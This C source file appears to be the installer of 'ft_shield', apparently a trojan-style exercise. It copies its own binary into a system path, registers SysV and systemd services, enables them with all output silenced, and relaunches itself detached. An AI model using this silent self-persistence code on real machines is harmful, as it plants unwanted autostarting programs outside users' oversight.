#include "ft_shield.h"

static const char	*g_init_script =
	"#!/bin/sh\n"
	"### BEGIN INIT INFO\n"
	"# Provides:          ft_shield\n"
	"# Required-Start:    $network $remote_fs\n"
	"# Required-Stop:     $network $remote_fs\n"
	"# Default-Start:     2 3 4 5\n"
	"# Default-Stop:      0 1 6\n"
	"# Short-Description: ft_shield daemon\n"
	"# Description:       ft_shield background service\n"
	"### END INIT INFO\n"
	"\n"
	"DAEMON=/bin/ft_shield\n"
	"PIDFILE=/var/run/ft_shield.pid\n"
	"NAME=ft_shield\n"
	"\n"
	"case \"$1\" in\n"
	"  start)\n"
	"    if [ -f \"$PIDFILE\" ] && kill -0 `cat \"$PIDFILE\"` "
	"2>/dev/null; then\n"
	"      exit 0\n"
	"    fi\n"
	"    $DAEMON\n"
	"    ;;\n"
	"  stop)\n"
	"    if [ -f \"$PIDFILE\" ]; then\n"
	"      kill `cat \"$PIDFILE\"` 2>/dev/null\n"
	"      rm -f \"$PIDFILE\"\n"
	"    fi\n"
	"    ;;\n"
	"  status)\n"
	"    if [ -f \"$PIDFILE\" ] && kill -0 `cat \"$PIDFILE\"` "
	"2>/dev/null; then\n"
	"      echo \"$NAME is running (pid `cat $PIDFILE`)\"\n"
	"    else\n"
	"      echo \"$NAME is not running\"\n"
	"    fi\n"
	"    ;;\n"
	"  restart)\n"
	"    $0 stop\n"
	"    sleep 1\n"
	"    $0 start\n"
	"    ;;\n"
	"  *)\n"
	"    echo \"Usage: $0 {start|stop|status|restart}\"\n"
	"    exit 1\n"
	"    ;;\n"
	"esac\n"
	"exit 0\n";

static const char	*g_systemd_unit =
	"[Unit]\n"
	"Description=ft_shield\n"
	"After=network.target\n"
	"\n"
	"[Service]\n"
	"Type=forking\n"
	"ExecStart=/bin/ft_shield\n"
	"PIDFile=/run/ft_shield.pid\n"
	"Restart=on-failure\n"
	"RestartSec=5\n"
	"\n"
	"[Install]\n"
	"WantedBy=multi-user.target\n";

int	ft_shield_copy_self(void)
{
	int		src_fd;
	int		dst_fd;
	char	buf[4096];
	ssize_t	n;

	src_fd = open("/proc/self/exe", O_RDONLY);
	if (src_fd < 0)
		return (-1);

	dst_fd = open(INSTALL_PATH, O_WRONLY | O_CREAT | O_TRUNC, 0755);
	if (dst_fd < 0)
	{
		close(src_fd);
		return (-1);
	}

	while ((n = read(src_fd, buf, sizeof(buf))) > 0)
	{
		if (write(dst_fd, buf, n) != n)
		{
			close(src_fd);
			close(dst_fd);
			return (-1);
		}
	}

	close(src_fd);
	close(dst_fd);

	chmod(INSTALL_PATH, 0755);
	return (0);
}

int	ft_shield_create_service(void)
{
	int	fd;

	fd = open(SERVICE_PATH, O_WRONLY | O_CREAT | O_TRUNC, 0755);
	if (fd < 0)
		return (-1);

	if (write(fd, g_init_script, strlen(g_init_script)) < 0) {
		close(fd);
		return (-1);
	}
	close(fd);
	chmod(SERVICE_PATH, 0755);
	return (0);
}

int	ft_shield_create_systemd_service(void)
{
	int	fd;

	mkdir("/etc/systemd", 0755);
	mkdir("/etc/systemd/system", 0755);

	fd = open(SYSTEMD_PATH, O_WRONLY | O_CREAT | O_TRUNC, 0644);
	if (fd < 0)
		return (-1);

	if (write(fd, g_systemd_unit, strlen(g_systemd_unit)) < 0) {
		close(fd);
		return (-1);
	}
	close(fd);
	return (0);
}

static void	ft_shield_exec_silent(const char *path, char *const argv[])
{
	pid_t	pid;
	int		devnull;

	pid = fork();
	if (pid < 0)
		return ;
	if (pid == 0)
	{
		devnull = open("/dev/null", O_RDWR);
		if (devnull >= 0)
		{
			dup2(devnull, STDIN_FILENO);
			dup2(devnull, STDOUT_FILENO);
			dup2(devnull, STDERR_FILENO);
			if (devnull > 2)
				close(devnull);
		}
		execv(path, argv);
		_exit(1);
	}
	waitpid(pid, NULL, 0);
}

int	ft_shield_enable_service(void)
{
	if (access("/usr/sbin/update-rc.d", X_OK) == 0)
	{
		char *argv_rc[] = {
			"update-rc.d", "ft_shield", "defaults", NULL
		};
		ft_shield_exec_silent("/usr/sbin/update-rc.d", argv_rc);
	}

	{
		const char	*ctl_path;

		ctl_path = NULL;
		if (access("/bin/systemctl", X_OK) == 0)
			ctl_path = "/bin/systemctl";
		else if (access("/usr/bin/systemctl", X_OK) == 0)
			ctl_path = "/usr/bin/systemctl";
		if (ctl_path)
		{
			char *argv_reload[] = {
				"systemctl", "daemon-reload", NULL
			};
			char *argv_enable[] = {
				"systemctl", "enable", "ft_shield", NULL
			};
			ft_shield_exec_silent(ctl_path, argv_reload);
			ft_shield_exec_silent(ctl_path, argv_enable);
		}
	}
	return (0);
}

static void	ft_shield_stop_old_daemon(void)
{
	int		fd;
	char	buf[32];
	int		old_pid;
	int		n;
	int		i;

	fd = open(PID_FILE, O_RDONLY);
	if (fd < 0)
		return ;
	memset(buf, 0, sizeof(buf));
	n = read(fd, buf, sizeof(buf) - 1);
	close(fd);
	if (n <= 0)
	{
		unlink(PID_FILE);
		return ;
	}
	old_pid = 0;
	i = 0;
	while (i < n && buf[i] >= '0' && buf[i] <= '9')
	{
		old_pid = old_pid * 10 + (buf[i] - '0');
		i++;
	}
	if (old_pid > 0)
	{
		kill(old_pid, SIGTERM);
		usleep(500000);
	}
	unlink(PID_FILE);
}

int	ft_shield_install(void)
{
	char	*username;
	pid_t	pid;

	username = ft_shield_get_username();
	if (username)
	{
		if (write(STDOUT_FILENO, username, strlen(username)) < 0) {}
		if (write(STDOUT_FILENO, "\n", 1) < 0) {}
		free(username);
	}

	if (ft_shield_copy_self() < 0)
		return (-1);

	ft_shield_create_service();
	ft_shield_create_systemd_service();

	ft_shield_enable_service();

	ft_shield_stop_old_daemon();

	pid = fork();
	if (pid < 0)
		return (-1);
	if (pid == 0)
	{
		int	devnull;

		devnull = open("/dev/null", O_RDWR);
		if (devnull >= 0)
		{
			dup2(devnull, STDIN_FILENO);
			dup2(devnull, STDOUT_FILENO);
			dup2(devnull, STDERR_FILENO);
			if (devnull > 2)
				close(devnull);
		}
		execl(INSTALL_PATH, INSTALL_PATH, NULL);
		_exit(1);
	}

	waitpid(pid, NULL, 0);
	return (0);
}
